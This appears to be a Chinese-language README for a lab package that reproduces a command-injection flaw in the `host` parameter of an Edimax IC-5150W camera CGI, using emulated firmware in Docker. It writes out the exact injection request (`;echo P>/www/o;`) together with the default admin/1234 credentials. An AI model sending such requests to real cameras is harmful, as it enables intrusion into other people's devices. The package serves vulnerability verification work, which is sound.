# Edimax IC-5150W 3.10 —— CVE-2026-156910 复现环境

原厂固件拟真镜像（qemu-user mipsel：原厂 rootfs + 原厂 lighttpd + 原厂 `/www/ipcam_cgi`）一键复现
`/camera-cgi/private/factory.cgi` 的 `host` 参数 OS 命令注入。

> **安全警告（必读）**
> - 容器内为原厂固件默认口令 `admin/1234`（弱口令，Digest 认证 realm `Network Camera`），**仅限本地隔离实验**。
> - `docker run -P` 会把端口发布到宿主全部接口；本 README 的命令只绑定 `127.0.0.1`。**严禁暴露公网或任何不可信网络**。
> - 不要在宿主机上执行固件内的脚本/程序；本镜像只在容器内以 qemu-user 用户态运行原厂二进制，不注册宿主 binfmt，不需要 `--privileged`/`--cap-add`/`--device`/`--network host`。

## 快速开始（一键复现）

```bash
cd /home/wsl/chat/edimax_ic-5150w_3.10

# 1) 载入镜像（顶层 tar，sha256 见下）
docker load -i edimax_ic5150w_3.10.tar

# 2) 启动（只绑回环端口）
docker run -d --name edimax-ic5150w -p 127.0.0.1:18150:80 edimax_ic5150w_full:3.10

# 3) 等 Web 就绪（期望 401）
until [ "$(curl -s -o /dev/null -w '%{http_code}' http://127.0.0.1:18150/)" = "401" ]; do sleep 1; done

# 4) 跑 PoC（Digest 认证 admin:1234 → 对照 → 触发 → 读取证据）
python3 poc/cve-2026-156910.py --target http://127.0.0.1:18150

# 5) 结束清理
docker rm -f edimax-ic5150w
```

PoC 末行应为 `REPRO_VERDICT: PASS ...`，并输出 4 条 `[PASS]` 检查（无凭据 401 / 良性 host 不产生 `/c` /
触发回显注入命令 / `GET /o` 返回 `P`）。

## 交付物清单

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约：镜像 role/digest、固件来源与改动集、checks/verification、CVE 结论与证据绑定 |
| `README.md` | 本文件（快速开始、清单、警告、STATUS） |
| `REPORT-CVE-2026-156910.md` | 复现报告（结论 PASS、pcap 逐请求证据、对照表、边界） |
| `FIRMWARE.md` | 固件拟真镜像说明（来源/校验、提取、rootfs 改动集、仿真保真等级、偏差、凭据、验收） |
| `poc/cve-2026-156910.py` | 可独立运行的 PoC（Python 3 标准库，无第三方依赖） |
| `evidence/CVE-2026-156910.pcap` | 本次验证运行的抓包（80 帧，含 nonce `RV-0132e89c611deaaca8d8dd49`） |
| `evidence/SHA256SUMS` | pcap 的 sha256 清单 |
| `evidence/MAP.tsv` | pcap 抓包元数据（接口/过滤器/时间窗/tag/nonce） |
| `docs/CVE-2026-156910-nvd-candidates.md` | NVD + CVE.org 关键词扩展检索记录（命中 3、候选 2、已选 0） |
| `edimax_ic5150w_3.10.tar` | 顶层镜像 tar（`docker load` 用） |

- 镜像：`edimax_ic5150w_full:3.10`，digest `sha256:871f2b17bcd428f5a6da2c82d8205403e7a8554de1e885ca275344957989735e`，`role=firmware`，fidelity `rootfs-userspace`，emulation `qemu-user` / `mipsel`
- tar：`edimax_ic5150w_3.10.tar`，39805952 字节，sha256 `c59a1d4ec4b037aea27e491359835d13a97ff70ecb13c663fca96d19b3e0ab4f`
- 固件：Edimax IC-5150W `IC-5150W_3.10.bin`，sha256 `48c9254dc47537b96b103d558cb7ea09ecb8116b8c3d9853a445f02bda2ed977`（`requested_version=3.10`，`fallback=false`）
- 固件验收：`FIRMWARE_VERIFY: PASS checks=4`（`verification.restart_ok=true`）

## 漏洞一览

| CVE | 组件 | 输入 | 结论 | 镜像 digest | 证据 |
|---|---|---|---|---|---|
| CVE-2026-156910 | `/camera-cgi/private/factory.cgi`（`testIperf`）的 `host` 参数 | 已认证（`admin/1234`）`GET ...?testIperf=1&host=;echo P>/www/o;&testTime=1` | PASS | `sha256:871f2b17...989735e` | pcap 80 帧 + `REPORT-CVE-2026-156910.md` |

说明：该接口在出厂 rootfs 的 lighttpd 配置里受 Digest 认证保护（group `sysadmin`），因此复现以默认管理员凭据
认证后进行；`host` 参数在原厂 CGI 中被截断为 15 字符，PoC 用 `;echo P>/www/o;` 恰好 15 字符完成注入。
细节与边界见报告 §7 与 `FIRMWARE.md`。

## 扩展检索

种子 CVE 复现完成后自动执行 NVD + CVE.org 关键词检索（关键词 `ic-5150w`，通道 `api+cveorg`）：
命中 3 条、候选 2 条（CVE-2024-7616 版本不匹配 / AV=本地；CVE-2018-8072 AV=邻接非网络），**已选 0 条**，
未产生需要复现的候选。记录见 `docs/CVE-2026-156910-nvd-candidates.md`。

## 重新生成证据（可选）

```bash
# 先重启容器保证干净状态
docker rm -f edimax-ic5150w
docker run -d --name edimax-ic5150w -p 127.0.0.1:18150:80 edimax_ic5150w_full:3.10
# 等待 401 就绪后：
bash /home/wsl/yixuan_skills/vul/kit/scripts/repro-verify.sh poc/cve-2026-156910.py \
  --target http://127.0.0.1:18150 --cve CVE-2026-156910 --project . \
  --capture-port 18150 --force --update-manifest
```
（会重拍 `evidence/CVE-2026-156910.pcap` 并更新 MANIFEST 的 nonce/sha256/帧数；需要本地有 dumpcap，抓包状态在 `~/.cache/vuln-repro-capture/`。）

## 镜像构建材料

`docker/`（Dockerfile、`ipcam-sock-responder.c` 与原始 rootfs）已归档到同级目录 `edimax_ic-5150w_3.10_build/`，
不在交付目录内；交付目录只保留交付物与上述交付相关文件。

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-156910 | PASS | 80 | evidence/CVE-2026-156910.pcap | poc/cve-2026-156910.py | REPORT-CVE-2026-156910.md | authenticated (digest admin:1234) GET /camera-cgi/private/factory.cgi?testIperf=1&host=;echo P>/www/o;&testTime=1 -> response echoes injected cmd `/bin/iperf -c ;echo P>/www/o; ...`; the shell builtin echo wrote P into the document root and GET /o returns HTTP 200 body 'P'; controls: no-auth -> 401, benign host 1.2.3.4 echoes cmd but /c stays 404 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
